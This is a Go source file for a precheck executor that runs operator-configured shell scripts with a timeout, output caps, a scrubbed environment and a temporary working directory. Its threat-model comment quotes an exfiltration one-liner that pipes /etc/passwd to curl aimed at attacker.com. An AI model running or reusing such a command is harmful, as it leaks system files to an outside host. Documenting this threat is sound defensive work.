package precheck

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"os"
	"os/exec"
	"strings"
	"time"
)

// stderrCap limits how much stderr we collect from a precheck script.
// Stderr is only used to build failure_reason on a skipped run; rendering
// 64 KiB of stack-trace in the autopilot run list is pointless. stdout
// keeps the full MaxOutputBytes because it gets forwarded to the agent.
const stderrCap = 4 * 1024

// truncatedMarker is appended (or substituted) when output exceeds the
// configured cap. Stays plain ASCII so it survives any downstream
// encoding without surprises. The same marker is recognised by the UI
// (packages/views/autopilots) so it can render the truncation hint
// natively rather than displaying it as literal text.
const truncatedMarker = "\n…[precheck output truncated]"

// ShellRequest is the per-trigger config parsed out of
// autopilot_trigger.precheck_config when precheck_kind='shell'.
//
// All fields are optional with sane defaults so a minimal config
// `{"script": "..."}` works. The handler is responsible for clamping
// timeout_ms and max_output_bytes against the server Config caps.
type ShellRequest struct {
	Script         string `json:"script"`
	TimeoutMs      int64  `json:"timeout_ms,omitempty"`
	MaxOutputBytes int64  `json:"max_output_bytes,omitempty"`
}

// ShellResult is what the shell evaluator returns to the service layer.
// Carries both the inputs to the dispatch path (Stdout becomes the
// run's trigger_payload eventPayload when Passed=true) and the audit
// trail for the skip case (ExitCode + Stderr + Duration).
type ShellResult struct {
	Passed       bool
	ExitCode     int
	Stdout       []byte
	Stderr       []byte
	Duration     time.Duration
	TimedOut     bool
	OutputCapped bool
	ErrCapped    bool
}

// ExecuteShell runs script with the configured shell, pipes stdin into
// it, and returns the result with stdout/stderr capped. The function
// trusts that the caller (the service layer + handler) has already:
//   - verified Config.AllowServerShell is true
//   - validated the script against the syntactic blacklist
//   - normalised timeout / max output against the server caps
//
// In other words: ExecuteShell is the leaf executor; policy lives in
// the handler. Splitting them keeps this function easy to unit-test
// (no env, no DB) and the policy easy to audit (one place).
//
// Threat model — what ExecuteShell does NOT defend against:
//   - A privileged operator who set AllowServerShell=true on a
//     multi-tenant server (the env opt-in is the gate; if it's flipped
//     wrongly, no amount of in-function hardening helps).
//   - Network exfiltration. The precheck runs with full network
//     access. There is no egress firewall here; the operator must run
//     multica in a container or a VPC if they need one.
//   - File-system read access. Cleaning $TMPDIR after execution does
//     not undo a `cat /etc/passwd | curl attacker.com` mid-script.
//   - CPU / memory exhaustion. We bound wall-clock time and output
//     volume, not RSS. A precheck spinning in a tight loop will burn
//     a core for `timeout_ms` and then be killed.
//
// What it DOES enforce:
//   - Wall-clock timeout via context cancellation + cmd.WaitDelay
//     (forces SIGKILL if the process ignores SIGTERM).
//   - Stdout / stderr collection cap via io.LimitReader.
//   - Environment scrubbing: the script inherits ONLY a tiny
//     whitelist (PATH, LANG, TZ, HOME-pointing-to-$TMPDIR). All
//     other server env vars — including DATABASE_URL, AWS_*,
//     auth secrets — are stripped.
//   - Working directory in a fresh os.MkdirTemp dir that is removed
//     on return, so scripts can scratch-write without polluting the
//     server's CWD.
//   - The reduced HOME is the temp dir, so libraries that drop
//     dotfiles into $HOME don't litter the server.
func ExecuteShell(ctx context.Context, cfg Config, req ShellRequest, stdin []byte) (ShellResult, error) {
	if !cfg.AllowServerShell {
		return ShellResult{}, errors.New("shell precheck disabled by server policy (MULTICA_ALLOW_SERVER_SHELL_PRECHECK=0)")
	}
	if strings.TrimSpace(req.Script) == "" {
		return ShellResult{}, errors.New("shell precheck script is empty")
	}

	timeout := time.Duration(req.TimeoutMs) * time.Millisecond
	if timeout <= 0 {
		timeout = cfg.DefaultTimeout
	}
	if timeout > cfg.MaxTimeout {
		timeout = cfg.MaxTimeout
	}

	maxOut := req.MaxOutputBytes
	if maxOut <= 0 || maxOut > cfg.MaxOutputBytes {
		maxOut = cfg.MaxOutputBytes
	}

	shell := cfg.Shell
	if shell == "" {
		shell = "/bin/sh"
	}

	// Fresh tmp dir per execution. The script may write scratch files;
	// we don't want those leaking across runs or competing with each
	// other when prechecks fire concurrently.
	workDir, err := os.MkdirTemp("", "multica-precheck-*")
	if err != nil {
		return ShellResult{}, fmt.Errorf("create precheck workdir: %w", err)
	}
	defer os.RemoveAll(workDir)

	execCtx, cancel := context.WithTimeout(ctx, timeout)
	defer cancel()

	cmd := exec.CommandContext(execCtx, shell, "-c", req.Script)
	cmd.Dir = workDir
	cmd.Env = scrubbedEnv(workDir)
	// WaitDelay covers the gap between SIGTERM (sent on context
	// cancellation) and SIGKILL. Without it, a script that traps SIGTERM
	// and refuses to exit blocks the calling goroutine forever — exactly
	// the failure mode the timeout was meant to prevent.
	cmd.WaitDelay = 2 * time.Second

	if len(stdin) > 0 {
		cmd.Stdin = bytes.NewReader(stdin)
	}

	stdoutBuf := &cappedBuffer{cap: maxOut}
	stderrBuf := &cappedBuffer{cap: stderrCap}
	cmd.Stdout = stdoutBuf
	cmd.Stderr = stderrBuf

	start := time.Now()
	runErr := cmd.Run()
	duration := time.Since(start)

	result := ShellResult{
		Stdout:       stdoutBuf.Bytes(),
		Stderr:       stderrBuf.Bytes(),
		Duration:     duration,
		OutputCapped: stdoutBuf.truncated,
		ErrCapped:    stderrBuf.truncated,
	}

	// context.DeadlineExceeded surfaces as an exec error. Distinguish
	// it from "script exited non-zero" because the skip reason differs
	// (timeout vs. exit-1) and the failure monitor groups them
	// differently in run-history rendering.
	if errors.Is(execCtx.Err(), context.DeadlineExceeded) {
		result.TimedOut = true
		result.ExitCode = -1
		return result, nil
	}

	if runErr != nil {
		var exitErr *exec.ExitError
		if errors.As(runErr, &exitErr) {
			result.ExitCode = exitErr.ExitCode()
			result.Passed = exitErr.ExitCode() == 0
			return result, nil
		}
		// Anything else (binary not found, permission denied on the
		// shell, the process group could not be set up). Treat as a
		// hard error — the caller maps it to a skip with reason
		// "precheck_error", not a normal exit-code path.
		result.ExitCode = -1
		return result, runErr
	}

	// runErr == nil means exit 0.
	result.Passed = true
	result.ExitCode = 0
	return result, nil
}

// scrubbedEnv returns the minimal env we expose to a precheck script.
// Anything sensitive on the server (DATABASE_URL, AWS_*, OAUTH_*) stays
// in the parent process and is not copied in. The whitelist is small
// on purpose — a precheck that needs more should be a tool call on the
// agent side, not a precheck.
//
// HOME is rewritten to the per-execution temp dir so libraries that
// drop dotfiles (.npmrc, .aws/credentials, .ssh/known_hosts) don't
// scribble in the server user's real home.
func scrubbedEnv(homeDir string) []string {
	out := []string{
		"PATH=" + lookupEnvOr("PATH", "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"),
		"HOME=" + homeDir,
		"LANG=" + lookupEnvOr("LANG", "C.UTF-8"),
		"LC_ALL=" + lookupEnvOr("LC_ALL", "C.UTF-8"),
		"TZ=" + lookupEnvOr("TZ", "UTC"),
		// Tell long-running curl invocations to not write into
		// $HOME/.netrc by default — the home rewrite already covers
		// the worst case but being explicit doesn't hurt.
		"NO_NETRC=1",
	}
	return out
}

func lookupEnvOr(k, fallback string) string {
	if v, ok := os.LookupEnv(k); ok && v != "" {
		return v
	}
	return fallback
}

// cappedBuffer collects up to cap bytes from an io.Writer source. Once
// the cap is hit, further writes are silently dropped and `truncated`
// flips to true so the caller can append a marker. Implements io.Writer
// directly (no goroutine) since exec.Cmd writes serially from a single
// pump goroutine; the lock is belt-and-braces.
type cappedBuffer struct {
	cap       int64
	buf       bytes.Buffer
	truncated bool
}

func (b *cappedBuffer) Write(p []byte) (int, error) {
	if int64(b.buf.Len()) >= b.cap {
		b.truncated = true
		return len(p), nil // pretend we wrote it — discarding silently
	}
	remaining := b.cap - int64(b.buf.Len())
	if int64(len(p)) <= remaining {
		return b.buf.Write(p)
	}
	// Partial write: take what fits, mark truncated.
	n, err := b.buf.Write(p[:remaining])
	b.truncated = true
	return n + (len(p) - int(remaining)), err
}

func (b *cappedBuffer) Bytes() []byte {
	if !b.truncated {
		return b.buf.Bytes()
	}
	// Reserve room for the marker even if it pushes total length
	// slightly past the cap — better to show "this was truncated" than
	// to silently drop the marker because we hit the cap exactly.
	out := make([]byte, 0, b.buf.Len()+len(truncatedMarker))
	out = append(out, b.buf.Bytes()...)
	out = append(out, []byte(truncatedMarker)...)
	return out
}

var _ io.Writer = (*cappedBuffer)(nil)

// MustMarshalShellRequest is a test helper that builds a ShellRequest's
// JSON form. Exposed only so the handler tests can construct fixtures
// without re-importing encoding/json in every spec.
func MustMarshalShellRequest(req ShellRequest) []byte {
	b, err := json.Marshal(req)
	if err != nil {
		panic(err)
	}
	return b
}
